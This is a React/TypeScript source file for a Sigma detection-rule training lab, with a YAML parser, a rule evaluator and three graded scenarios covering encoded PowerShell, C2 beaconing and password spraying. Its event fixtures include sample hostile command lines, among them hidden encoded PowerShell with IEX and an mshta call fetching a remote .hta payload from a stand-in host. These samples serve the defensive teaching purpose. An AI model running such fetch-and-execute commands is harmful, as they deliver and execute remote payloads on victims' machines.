'use client'

// ============================================================
// Sigma Lab (v25) — the interactive Sigma rule-writing bench the
// DET-401 lessons teach toward. A self-contained Sigma YAML subset:
//   • parse — indentation-based Sigma structure (title, logsource,
//     detection with named selections + modifiers + condition)
//   • evaluate — field matchers (contains/startswith/endswith/re),
//     lists as OR, maps as AND, keywords, conditions
//     (and/or/not, "1 of X*", "all of them", "X of them")
//   • test — run the rule against a canned event set with a goal
//     (fire on malicious, stay silent on benign) and grade the result
// No dependencies: the value is writing the YAML by hand and seeing
// exactly which event fired and why — the detection-engineering loop.
// ============================================================

import { useMemo, useState } from 'react'
import { FlaskConical, Play, CheckCircle2, XCircle, RotateCcw, ChevronDown, ChevronUp, FileCode2 } from 'lucide-react'
import { cn } from '@/lib/utils'
import { AiButton, AiPanel, useAiTask } from './ai/ai-kit'
import type { SigmaReviewData } from '@/lib/soc/ai-tasks'

/* ---------------- Sigma YAML subset parser ---------------- */

interface SigmaSelection { [field: string]: string[] | string }
interface SigmaRule {
  title: string
  id?: string
  status?: string
  description?: string
  logsource?: { category?: string; product?: string; service?: string }
  detection: { selections: Record<string, SigmaSelection | string[] | string>; condition: string; timeframe?: string }
  falsepositives?: string[]
  level?: string
  tags?: string[]
}

function stripQuotes(v: string): string {
  const t = v.trim()
  if ((t.startsWith('"') && t.endsWith('"')) || (t.startsWith("'") && t.endsWith("'"))) return t.slice(1, -1)
  return t
}

/** Parse inline list "[a, b]" or scalar into string[] */
function parseValueList(raw: string): string[] {
  const t = raw.trim()
  if (t.startsWith('[') && t.endsWith(']')) {
    return t.slice(1, -1).split(',').map((x) => stripQuotes(x)).filter((x) => x.length > 0)
  }
  return [stripQuotes(t)]
}

interface ParseResult { ok: boolean; rule?: SigmaRule; errors: string[] }

/**
 * Minimal indentation-aware Sigma YAML parser. Handles the canonical shapes
 * the lessons teach: top-level scalars, one-level maps (logsource), the
 * detection map with named selections whose values are scalars, inline lists,
 * block lists, or one-level field maps. NOT a general YAML parser — invalid
 * shapes surface as readable errors, which is part of the lesson.
 */
export function parseSigmaYaml(text: string): ParseResult {
  const errors: string[] = []
  const lines = text.split('\n')
  const rule: Partial<SigmaRule> = { title: '' }
  const selections: Record<string, SigmaSelection | string[] | string> = {}
  let inDetection = false
  let inLogsource = false
  let currentSelection: string | null = null
  let currentSelectionField: string | null = null
  let condition: string | null = null
  let timeframe: string | null = null
  let sawDetection = false

  const pushError = (ln: number, msg: string) => errors.push(`line ${ln}: ${msg}`)
  // v25 fix: block-list support ("falsepositives:\n  - item") — track the last
  // list-bearing top-level key so "- item" lines append instead of erroring.
  let lastListKey: 'falsepositives' | 'tags' | null = null

  for (let i = 0; i < lines.length; i++) {
    const raw = lines[i]
    const ln = i + 1
    if (!raw.trim() || raw.trim().startsWith('#')) continue
    const indent = raw.length - raw.trimStart().length
    const trimmed = raw.trim()
    // block-list item under falsepositives/tags
    if (trimmed.startsWith('- ') && lastListKey && indent > 0) {
      const item = stripQuotes(trimmed.slice(2))
      if (lastListKey === 'falsepositives') rule.falsepositives = [...(rule.falsepositives ?? []), item]
      else rule.tags = [...(rule.tags ?? []), item]
      continue
    }
    if (trimmed.startsWith('- ')) { pushError(ln, `list item "${trimmed}" has no parent list key (falsepositives/tags)`); continue }
    const colon = trimmed.indexOf(':')
    if (colon === -1) { pushError(ln, `expected "key: value" — got "${trimmed}"`); continue }
    const key = stripQuotes(trimmed.slice(0, colon))
    const rest = trimmed.slice(colon + 1).trim()

    if (indent === 0) {
      inDetection = key === 'detection'
      inLogsource = key === 'logsource'
      currentSelection = null
      currentSelectionField = null
      lastListKey = key === 'falsepositives' || key === 'tags' ? key : null
      if (inDetection) { sawDetection = true; continue }
      if (key === 'condition') { condition = rest; continue } // flat fallback
      if (rest === '') continue
      if (key === 'title') rule.title = stripQuotes(rest)
      else if (key === 'id') rule.id = stripQuotes(rest)
      else if (key === 'status') rule.status = stripQuotes(rest)
      else if (key === 'description') rule.description = stripQuotes(rest)
      else if (key === 'level') rule.level = stripQuotes(rest)
      else if (key === 'falsepositives') rule.falsepositives = rest.startsWith('[') ? parseValueList(rest) : rest ? [stripQuotes(rest)] : []
      else if (key === 'tags') rule.tags = rest.startsWith('[') ? parseValueList(rest) : undefined
      else if (key === 'logsource' || key === 'detection') { /* container — handled above */ }
      else { pushError(ln, `unknown top-level key "${key}" (Sigma allows title, id, status, description, logsource, detection, falsepositives, level, tags)`) }
      continue
    }

    if (inLogsource && indent > 0) {
      rule.logsource = { ...(rule.logsource ?? {}), [key]: stripQuotes(rest) }
      continue
    }

    if (inDetection) {
      // selection name level (e.g. "sel_b64:" or "condition: ...")
      if (indent <= 2 && key === 'condition') { condition = rest; currentSelection = null; currentSelectionField = null; continue }
      if (indent <= 2 && key === 'timeframe') { timeframe = stripQuotes(rest); continue }
      if (indent <= 2) {
        if (!rest) { currentSelection = key; currentSelectionField = null; selections[key] ??= {} }
        else { currentSelection = key; selections[key] = parseValueList(rest); currentSelectionField = null } // keyword-style list selection
        continue
      }
      // field level inside a selection (indent > 2)
      if (currentSelection) {
        const sel = selections[currentSelection]
        if (!sel || Array.isArray(sel) || typeof sel === 'string') {
          pushError(ln, `field "${key}" inside keyword-list selection "${currentSelection}" — convert the selection to a field map`)
          continue
        }
        sel[key] = parseValueList(rest)
        currentSelectionField = key
        continue
      }
      pushError(ln, `indented line "${key}:" outside any selection — check the YAML nesting`)
      continue
    }

    pushError(ln, `content outside detection/logsource — every matcher belongs under "detection:"`)
  }

  // block-list continuation support: lines starting with "- " under a list key
  // are handled implicitly by parseValueList for inline lists; block lists in
  // selections are rare in lessons — if present they error above, which is
  // acceptable for a teaching subset.

  if (!rule.title) errors.push('missing "title:" — every Sigma rule names what it detects')
  if (!sawDetection) errors.push('missing "detection:" block')
  if (sawDetection && !condition) errors.push('missing "condition:" inside detection')
  if (sawDetection && Object.keys(selections).length === 0) errors.push('detection block has no selections')
  for (const [name, sel] of Object.entries(selections)) {
    if (sel && typeof sel === 'object' && !Array.isArray(sel) && Object.keys(sel).length === 0) {
      errors.push(`selection "${name}" is empty — it needs at least one field or keyword`)
    }
  }
  if (errors.length) return { ok: false, errors }
  return {
    ok: true,
    errors: [],
    rule: {
      title: rule.title ?? '',
      id: rule.id,
      status: rule.status,
      description: rule.description,
      level: rule.level,
      logsource: rule.logsource,
      detection: { selections, condition: condition ?? '', timeframe: timeframe ?? undefined },
      falsepositives: rule.falsepositives,
    },
  }
}

/* ---------------- Sigma evaluation engine ---------------- */

const MODIFIER_RE = /^(.*?)\s*\|\s*(contains|startswith|endswith|re|lt|gt|lte|gte)\s*$/i

function matchFieldValue(actual: string | number | undefined | null, expected: string, modifiers: string[]): boolean {
  const a = String(actual ?? '').toLowerCase()
  let e = expected.toLowerCase()
  let m = [...modifiers]
  // shorthand: value already ends with * → prefix match
  if (!m.length && e.startsWith('*') && e.endsWith('*') && e.length > 2) { m = ['contains']; e = e.slice(1, -1) }
  else if (!m.length && e.endsWith('*') && !e.startsWith('*')) { m = ['startswith']; e = e.slice(0, -1) }
  for (const mod of m) {
    if (mod === 'contains') { if (!a.includes(e)) return false }
    else if (mod === 'startswith') { if (!a.startsWith(e)) return false }
    else if (mod === 'endswith') { if (!a.endsWith(e)) return false }
    else if (mod === 're') { try { if (!(new RegExp(expected, 'i')).test(String(actual ?? ''))) return false } catch { return false } }
    else if (mod === 'lt' || mod === 'gt' || mod === 'lte' || mod === 'gte') {
      const av = Number(actual ?? NaN)
      const ev = Number(expected)
      if (Number.isNaN(av) || Number.isNaN(ev)) return false
      if (mod === 'lt' && !(av < ev)) return false
      if (mod === 'gt' && !(av > ev)) return false
      if (mod === 'lte' && !(av <= ev)) return false
      if (mod === 'gte' && !(av >= ev)) return false
    }
  }
  if (m.length) return true
  return a === e
}

/** Match one selection against one event. Returns matched field names for the drill-down. */
export function matchSelection(sel: SigmaSelection | string[] | string, ev: Record<string, string | number>): { hit: boolean; fields: string[] } {
  if (typeof sel === 'string') return { hit: Object.values(ev).some((v) => String(v).toLowerCase().includes(sel.toLowerCase())), fields: ['keywords'] }
  if (Array.isArray(sel)) {
    const hit = sel.some((kw) => Object.values(ev).some((v) => String(v).toLowerCase().includes(kw.toLowerCase())))
    return { hit, fields: hit ? ['keywords'] : [] }
  }
  const matched: string[] = []
  let hit = true
  for (const [rawField, expected] of Object.entries(sel)) {
    const m = MODIFIER_RE.exec(rawField)
    const field = (m ? m[1] : rawField).trim()
    const mods = m ? [m[2].toLowerCase()] : []
    const values = Array.isArray(expected) ? expected : [expected]
    // a field with a list of values = OR across the values, AND across fields
    const fieldHit = values.some((v) => matchFieldValue(ev[field], v, mods))
    if (fieldHit) matched.push(field)
    else hit = false
  }
  return { hit, fields: matched }
}

/** Evaluate the condition against named selection results. Supports:
 *  single selection, "A and B", "A or B", "not A", "1 of X*", "all of X*",
 *  "1 of them", "all of them", "X of them". */
export function evalCondition(condition: string, results: Record<string, boolean>): { hit: boolean; error?: string } {
  const cond = condition.trim()
  const names = Object.keys(results)
  const ofMatch = /^(\d+|all)\s+of\s+(\*|them|[\w*]+)$/i.exec(cond)
  if (ofMatch) {
    const n = ofMatch[1].toLowerCase()
    const target = ofMatch[2].toLowerCase()
    const pool = target === 'them' || target === '*'
      ? names
      : target.endsWith('*')
        ? names.filter((x) => x.toLowerCase().startsWith(target.slice(0, -1)))
        : [ofMatch[2]]
    if (!pool.length) return { hit: false, error: `condition references no selections ("${cond}")` }
    const hits = pool.filter((x) => results[x]).length
    if (n === 'all') return { hit: hits === pool.length }
    return { hit: hits >= Number(n) }
  }
  // boolean grammar over selection names — tokenize and evaluate
  const tokens = cond.split(/\s+/)
  // handle NOT prefix
  let negate = false
  const evalToken = (t: string): boolean | null => {
    const clean = t.toLowerCase()
    if (clean === 'and' || clean === 'or' || clean === 'not') return null
    if (!(clean in results)) return null
    return results[clean]
  }
  if (/^not\s/i.test(cond)) {
    negate = true
    tokens.shift()
  }
  if (tokens.length === 1) {
    const v = evalToken(tokens[0])
    if (v === null) return { hit: false, error: `condition references unknown selection "${tokens[0]}"` }
    return { hit: negate ? !v : v }
  }
  // left-to-right and/or (no precedence mixing in the teaching subset — a
  // mixed and/or without parentheses surfaces as an error, like real backends)
  const hasAnd = tokens.some((t) => t.toLowerCase() === 'and')
  const hasOr = tokens.some((t) => t.toLowerCase() === 'or')
  if (hasAnd && hasOr) return { hit: false, error: 'mixed "and"/"or" without grouping is ambiguous — split into two selections' }
  let acc: boolean | null = null
  let op: 'and' | 'or' | null = null
  for (const t of tokens) {
    const lower = t.toLowerCase()
    if (lower === 'and' || lower === 'or') { op = lower as 'and' | 'or'; continue }
    const v = evalToken(t)
    if (v === null) return { hit: false, error: `condition references unknown selection "${t}"` }
    if (acc === null) acc = v
    else acc = op === 'or' ? (acc || v) : (acc && v)
  }
  const hit = acc ?? false
  return { hit: negate ? !hit : hit }
}

/* ---------------- training scenarios ---------------- */

type Ev = Record<string, string | number> & { _id: string; _label: string }

interface SigmaScenario {
  id: string
  name: string
  brief: string
  goal: string
  mustFire: string[]      // _ids that MUST fire
  mustSilence: string[]   // _ids that must NOT fire
  starter: string         // intentionally imperfect starter YAML
  events: Ev[]
}

const SIGMA_SCENARIOS: SigmaScenario[] = [
  {
    id: 'lolbin',
    name: 'Encoded PowerShell from Office parents',
    brief: 'Sysmon Event ID 1 process creations. Three carry encoded-launcher behavior; two are software-deployment PowerShell you must NOT flag; one is not PowerShell at all.',
    goal: 'Fire on E1, E2, E3 — stay silent on E4, E5, E6.',
    mustFire: ['E1', 'E2', 'E3'],
    mustSilence: ['E4', 'E5', 'E6'],
    starter: `title: Suspicious PowerShell encoded command execution
status: experimental
description: Office parents spawning PowerShell with encoded commands
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    EventID: 1
    Image|endswith: powershell.exe
  condition: selection
falsepositives:
  - software deployment
level: high
`,
    events: [
      { _id: 'E1', _label: 'WINWORD spawned powershell -enc', EventID: 1, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe', ParentImage: 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE', CommandLine: 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA' },
      { _id: 'E2', _label: 'EXCEL spawned powershell -enc via FromBase64String', EventID: 1, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe', ParentImage: 'C:\\Program Files\\Microsoft Office\\EXCEL.EXE', CommandLine: 'powershell.exe -w hidden -c "IEX([System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String(\'JABjAD0ATgBlAHcALQBPAGIA\')))"' },
      { _id: 'E3', _label: 'mshta fetching remote .hta', EventID: 1, Image: 'C:\\Windows\\System32\\mshta.exe', ParentImage: 'C:\\Program Files\\Microsoft Office\\OUTLOOK.EXE', CommandLine: 'mshta.exe http://cdn-sync.example/payload.hta' },
      { _id: 'E4', _label: 'SCCM deployment PowerShell (benign)', EventID: 1, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe', ParentImage: 'C:\\Windows\\CCM\\SCClient.exe', CommandLine: 'powershell.exe -ExecutionPolicy Bypass -File C:\\Windows\\CCM\\install-app.ps1' },
      { _id: 'E5', _label: 'RMM update PowerShell (benign)', EventID: 1, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe', ParentImage: 'C:\\Program Files\\RMM\\rmmSvc.exe', CommandLine: 'powershell.exe -Command Get-Service | Out-File C:\\rmm\\health.txt' },
      { _id: 'E6', _label: 'Notepad (irrelevant)', EventID: 1, Image: 'C:\\Windows\\System32\\notepad.exe', ParentImage: 'C:\\Windows\\Explorer.EXE', CommandLine: 'notepad.exe C:\\Users\\analyst\\notes.txt' },
    ],
  },
  {
    id: 'beacon',
    name: 'Low-jitter C2 beaconing vs backup sync',
    brief: 'Proxy flow records. HOST-A beacons to a rare destination at fixed intervals; the backup server talks to its vendor CDN with the same COUNT — only the fields you pick can separate them.',
    goal: 'Fire on F2, F4 — stay silent on F1, F3, F5.',
    mustFire: ['F2', 'F4'],
    mustSilence: ['F1', 'F3', 'F5'],
    starter: `title: Periodic egress beaconing to rare destination
status: experimental
description: workstation beacon pattern vs allowlisted sync
logsource:
  category: proxy
  product: network
detection:
  selection_count:
    connections: 48
  condition: selection_count
falsepositives:
  - backup replication
level: high
`,
    events: [
      { _id: 'F1', _label: 'backup server → vendor CDN (allowlisted)', src_host: 'BKUP-01', dst_domain: 'backup-cdn.vendor.example', dst_ip: '198.51.100.7', connections: 48, avg_interval_s: 300, user_agent: 'backup-agent/2.4' },
      { _id: 'F2', _label: 'WS-3107 → rare domain, fixed 60s', src_host: 'WS-3107', dst_domain: 'cdn-sync.example', dst_ip: '203.0.113.66', connections: 48, avg_interval_s: 60, user_agent: 'Mozilla/5.0 (compatible)' },
      { _id: 'F3', _label: 'WS-1188 → SaaS (many connections, expected)', src_host: 'WS-1188', dst_domain: 'tenant.zoom.example', dst_ip: '198.51.100.200', connections: 240, avg_interval_s: 15, user_agent: 'ZoomClient/6.0' },
      { _id: 'F4', _label: 'WS-2044 → rare domain, fixed 90s', src_host: 'WS-2044', dst_domain: 'metrics-cdn.example', dst_ip: '203.0.113.91', connections: 40, avg_interval_s: 90, user_agent: 'Mozilla/5.0 (compatible)' },
      { _id: 'F5', _label: 'WS-3107 browsing (human timing)', src_host: 'WS-3107', dst_domain: 'news.example', dst_ip: '198.51.100.44', connections: 12, avg_interval_s: 0, user_agent: 'Mozilla/5.0 (Windows NT)' },
    ],
  },
  {
    id: 'spray',
    name: 'Password spray across many accounts',
    brief: 'Identity-provider sign-in events. One source tests one password across many accounts (spray); one source hammers one account (brute force — a different rule); one is the mail relay doing legit AUTH.',
    goal: 'Fire on S1 — stay silent on S2, S3.',
    mustFire: ['S1'],
    mustSilence: ['S2', 'S3'],
    starter: `title: Password spraying against the identity plane
status: experimental
description: one source, many distinct target accounts
logsource:
  category: authentication
  product: entra-id
detection:
  selection:
    result: failure
  condition: selection
falsepositives:
  - mail relay auth
level: high
`,
    events: [
      { _id: 'S1', _label: '185.2.x.x — 41 failures / 38 distinct users', src_ip: '185.2.44.9', result: 'failure', distinct_users: 38, failures: 41, successful_logins: 0 },
      { _id: 'S2', _label: 'relay.corp.example — 500 failures / 1 user', src_ip: '10.20.0.15', result: 'failure', distinct_users: 1, failures: 500, successful_logins: 500 },
      { _id: 'S3', _label: '203.0.113.9 — 12 failures / 1 user (typo lockout)', src_ip: '203.0.113.9', result: 'failure', distinct_users: 1, failures: 12, successful_logins: 0 },
    ],
  },
]

/* ---------------- the component ---------------- */

interface TestOutcome {
  fired: Array<{ ev: Ev; why: string[] }>
  silent: Array<{ ev: Ev; why?: string[] }>
  parseOk: boolean
  parseErrors: string[]
  condError?: string
  pass: boolean
}

export function SigmaLab() {
  const [open, setOpen] = useState(false)
  const [scenarioId, setScenarioId] = useState(SIGMA_SCENARIOS[0].id)
  const [yaml, setYaml] = useState(SIGMA_SCENARIOS[0].starter)
  const [outcome, setOutcome] = useState<TestOutcome | null>(null)
  // v42: the AI detection-engineering coach — reviews the CURRENT yaml
  // against the last run. Socratic by contract: it never writes the
  // solution rule (enforced server-side in the prompt + fallback).
  const coach = useAiTask<SigmaReviewData>('sigma-review')

  const scenario = SIGMA_SCENARIOS.find((s) => s.id === scenarioId) ?? SIGMA_SCENARIOS[0]

  const pickScenario = (id: string) => {
    const s = SIGMA_SCENARIOS.find((x) => x.id === id) ?? SIGMA_SCENARIOS[0]
    setScenarioId(id)
    setYaml(s.starter)
    setOutcome(null)
    coach.clear()
  }

  const askCoach = () => {
    // parse fresh inside the handler — the render memo (parsedPreview)
    // stays a pure render concern for the compiler
    const preview = parseSigmaYaml(yaml)
    void coach.run({
      scenario: scenario.name,
      brief: scenario.brief,
      goal: scenario.goal,
      mustFire: scenario.mustFire,
      mustSilence: scenario.mustSilence,
      yaml,
      fired: outcome?.parseOk ? outcome.fired.map((f) => f.ev._id) : [],
      silent: outcome?.parseOk ? outcome.silent.map((s) => s.ev._id) : scenario.events.map((e) => e._id),
      parseErrors: outcome && !outcome.parseOk ? outcome.parseErrors : preview.ok ? [] : preview.errors,
    })
  }

  const run = () => {
    const parsed = parseSigmaYaml(yaml)
    if (!parsed.ok || !parsed.rule) {
      setOutcome({ fired: [], silent: [], parseOk: false, parseErrors: parsed.errors, pass: false })
      return
    }
    const rule = parsed.rule
    const results: Record<string, boolean> = {}
    const fieldMap: Record<string, string[]> = {}
    for (const [name, sel] of Object.entries(rule.detection.selections)) {
      results[name] = scenario.events.every(() => true) // placeholder reset
      // evaluate per event below; store per-event hits instead
      delete results[name]
    }
    const fired: TestOutcome['fired'] = []
    const silent: TestOutcome['silent'] = []
    let condError: string | undefined
    for (const ev of scenario.events) {
      const perEvent: Record<string, boolean> = {}
      const perEventFields: Record<string, string[]> = {}
      for (const [name, sel] of Object.entries(rule.detection.selections)) {
        const r = matchSelection(sel, ev)
        perEvent[name] = r.hit
        perEventFields[name] = r.fields
      }
      const cond = evalCondition(rule.detection.condition, perEvent)
      if (cond.error && !condError) condError = cond.error
      if (cond.hit) fired.push({ ev, why: Object.entries(perEventFields).filter(([, f]) => f.length).map(([n, f]) => `${n} (${f.join(', ')})`) })
      else silent.push({ ev })
    }
    const firedIds = new Set(fired.map((f) => f.ev._id))
    const pass = scenario.mustFire.every((id) => firedIds.has(id)) && scenario.mustSilence.every((id) => !firedIds.has(id)) && !condError
    setOutcome({ fired, silent, parseOk: true, parseErrors: [], condError, pass })
    void results; void fieldMap
  }

  const parsedPreview = useMemo(() => parseSigmaYaml(yaml), [yaml])

  return (
    <div className="rounded-xl border border-violet-500/25 bg-violet-500/[0.03]">
      <button className="flex w-full items-center gap-2 p-4 text-left" onClick={() => setOpen((v) => !v)}>
        <FlaskConical className="h-4 w-4 shrink-0 text-violet-400" />
        <div className="min-w-0 flex-1">
          <div className="flex flex-wrap items-center gap-2">
            <span className="text-sm font-bold text-zinc-100">Sigma Lab</span>
            <span className="rounded border border-violet-500/40 bg-violet-500/10 px-1.5 py-0.5 font-mono text-[9px] font-bold uppercase text-violet-700 dark:text-violet-300">write · run · tune</span>
          </div>
          <p className="mt-0.5 text-[11px] leading-snug text-zinc-500">Author a real Sigma YAML rule, run it against a canned event set, and tune it until it fires on the malicious events and stays silent on the benign ones — the exact discipline DET-401 teaches.</p>
        </div>
        {open ? <ChevronUp className="h-4 w-4 shrink-0 text-zinc-500" /> : <ChevronDown className="h-4 w-4 shrink-0 text-zinc-500" />}
      </button>

      {open ? (
        <div className="space-y-3 border-t border-violet-500/20 p-4">
          {/* scenario picker */}
          <div className="flex flex-wrap gap-1.5">
            {SIGMA_SCENARIOS.map((s) => (
              <button key={s.id} onClick={() => pickScenario(s.id)}
                className={cn('rounded border px-2.5 py-1 text-[10px] font-bold transition-colors',
                  scenarioId === s.id ? 'border-violet-500/60 bg-violet-500/15 text-violet-700 dark:text-violet-200' : 'border-zinc-800 text-zinc-500 hover:border-zinc-600 hover:text-zinc-300')}>
                {s.name}
              </button>
            ))}
          </div>
          <p className="text-[11px] leading-relaxed text-zinc-400">{scenario.brief}</p>
          <div className="rounded border border-amber-500/30 bg-amber-500/5 px-2.5 py-1.5 text-[10.5px] font-semibold text-amber-700 dark:text-amber-300">
            Goal: {scenario.goal}
          </div>

          <div className="grid gap-3 lg:grid-cols-2">
            {/* editor */}
            <div>
              <div className="mb-1 flex items-center justify-between">
                <span className="flex items-center gap-1 text-[10px] font-bold uppercase tracking-wider text-zinc-500"><FileCode2 className="h-3 w-3" /> sigma rule (YAML)</span>
                <button onClick={() => { setYaml(scenario.starter); setOutcome(null) }}
                  className="inline-flex items-center gap-1 rounded border border-zinc-700 px-1.5 py-0.5 text-[9px] font-bold uppercase text-zinc-500 hover:text-zinc-300">
                  <RotateCcw className="h-2.5 w-2.5" /> reset starter
                </button>
              </div>
              <textarea
                value={yaml}
                onChange={(e) => setYaml(e.target.value)}
                spellCheck={false}
                rows={16}
                className="w-full rounded-lg border border-zinc-700 bg-zinc-950/80 p-3 font-mono text-[11px] leading-relaxed text-cyan-100/90 focus:border-violet-500/60 focus:outline-none"
              />
              {!parsedPreview.ok ? (
                <ul className="mt-1.5 space-y-0.5">
                  {parsedPreview.errors.slice(0, 4).map((e, i) => (
                    <li key={i} className="flex items-start gap-1 font-mono text-[9.5px] text-rose-400"><XCircle className="mt-0.5 h-2.5 w-2.5 shrink-0" /> {e}</li>
                  ))}
                </ul>
              ) : (
                <p className="mt-1.5 font-mono text-[9.5px] text-emerald-400">YAML parsed ✓ · {Object.keys(parsedPreview.rule?.detection.selections ?? {}).length} selection(s) · condition: {parsedPreview.rule?.detection.condition}</p>
              )}
            </div>

            {/* runner */}
            <div>
              <div className="mb-1 flex items-center justify-between">
                <span className="text-[10px] font-bold uppercase tracking-wider text-zinc-500">test run — {scenario.events.length} events</span>
                <div className="flex items-center gap-1.5">
                  <AiButton onClick={askCoach} busy={coach.busy} label="AI rule coach" className="h-7 border-violet-500/40 text-violet-300 hover:border-violet-400/70 hover:text-violet-200" />
                  <button onClick={run}
                    className="inline-flex items-center gap-1.5 rounded bg-violet-600 px-3 py-1.5 text-[11px] font-bold text-white transition-colors hover:bg-violet-500">
                    <Play className="h-3 w-3" /> Validate &amp; run
                  </button>
                </div>
              </div>
              {outcome ? (
                outcome.parseOk ? (
                  <div className="space-y-2">
                    {outcome.condError ? (
                      <div className="rounded border border-rose-500/40 bg-rose-500/10 px-2.5 py-1.5 font-mono text-[10px] text-rose-300">condition error: {outcome.condError}</div>
                    ) : (
                      <div className={cn('rounded border px-2.5 py-1.5 text-[11px] font-bold',
                        outcome.pass ? 'border-emerald-500/50 bg-emerald-500/10 text-emerald-700 dark:text-emerald-300' : 'border-amber-500/50 bg-amber-500/10 text-amber-700 dark:text-amber-300')}>
                        {outcome.pass ? '✓ PASS — fires exactly on the malicious set' : '○ Not there yet — compare fired vs goal'}
                      </div>
                    )}
                    <div className="max-h-72 space-y-1 overflow-y-auto pr-1">
                      {scenario.events.map((ev) => {
                        const f = outcome.fired.find((x) => x.ev._id === ev._id)
                        return (
                          <div key={ev._id} className={cn('rounded border px-2.5 py-1.5 font-mono text-[10px]', f ? 'border-rose-500/40 bg-rose-500/[0.07]' : 'border-zinc-800 bg-zinc-950/50')}>
                            <div className="flex items-center gap-1.5">
                              <span title={f ? 'rule fired' : 'silent'} className="inline-flex">{f ? <XCircle className="h-3 w-3 shrink-0 text-rose-400" /> : <CheckCircle2 className="h-3 w-3 shrink-0 text-emerald-500/70" />}</span>
                              <span className="font-bold text-zinc-300">{ev._id}</span>
                              <span className="min-w-0 flex-1 truncate text-zinc-400">{ev._label}</span>
                              <span className={cn('shrink-0 text-[8.5px] font-bold uppercase', f ? 'text-rose-400' : 'text-zinc-600')}>{f ? 'FIRED' : 'silent'}</span>
                            </div>
                            {f ? <div className="mt-0.5 pl-5 text-[9px] text-zinc-500">matched: {f.why.join(' + ')}</div> : null}
                          </div>
                        )
                      })}
                    </div>
                    <p className="text-[9.5px] leading-relaxed text-zinc-600">
                      Tuning hints: value modifiers (<span className="font-mono">|contains</span>, <span className="font-mono">|endswith</span>, <span className="font-mono">|re</span>) tighten a field; lists are OR, fields are AND; <span className="font-mono">1 of sel_*</span> and <span className="font-mono">all of them</span> compose selections. A rule that fires on the benign rows needs a precondition, not a lower threshold.
                    </p>
                  </div>
                ) : (
                  <div className="rounded border border-rose-500/40 bg-rose-500/10 p-2.5">
                    <div className="text-[11px] font-bold text-rose-400">YAML did not parse</div>
                    <ul className="mt-1 space-y-0.5">
                      {outcome.parseErrors.map((e, i) => <li key={i} className="font-mono text-[9.5px] text-rose-300">{e}</li>)}
                    </ul>
                  </div>
                )
              ) : (
                <div className="rounded border border-dashed border-zinc-800 p-4 text-center text-[10.5px] text-zinc-500">
                  The starter rule is deliberately too broad — it fires on the benign rows too. Tighten the selection (add the discriminator field) until the run passes.
                </div>
              )}

              {coach.data || coach.error ? (
                <AiPanel
                  title="AI rule coach"
                  busy={coach.busy}
                  error={coach.error}
                  source={coach.source}
                  onRetry={askCoach}
                  onClose={coach.clear}
                  note="socratic — it coaches, never writes the rule"
                >
                  {coach.data ? (
                    <div className="space-y-2">
                      <p className="text-[11.5px] leading-relaxed text-zinc-300">{coach.data.read}</p>
                      {coach.data.gaps.length ? (
                        <ul className="space-y-1.5">
                          {coach.data.gaps.map((g, i) => (
                            <li key={i} className="flex items-start gap-1.5 text-[11px] leading-relaxed text-zinc-400">
                              <span className="mt-1 h-1 w-1 shrink-0 rounded-full bg-violet-400" /> {g}
                            </li>
                          ))}
                        </ul>
                      ) : null}
                      <div className="rounded border border-violet-500/30 bg-violet-500/[0.06] px-2.5 py-1.5 text-[11px] font-semibold text-violet-700 dark:text-violet-200">
                        Next: {coach.data.next}
                      </div>
                      {coach.data.concepts.length ? (
                        <div className="flex flex-wrap gap-1">
                          {coach.data.concepts.map((c, i) => (
                            <span key={i} className="rounded border border-zinc-700/80 bg-zinc-900/60 px-1.5 py-0.5 font-mono text-[9px] text-zinc-500">{c}</span>
                          ))}
                        </div>
                      ) : null}
                    </div>
                  ) : null}
                </AiPanel>
              ) : null}
            </div>
          </div>
        </div>
      ) : null}
    </div>
  )
}
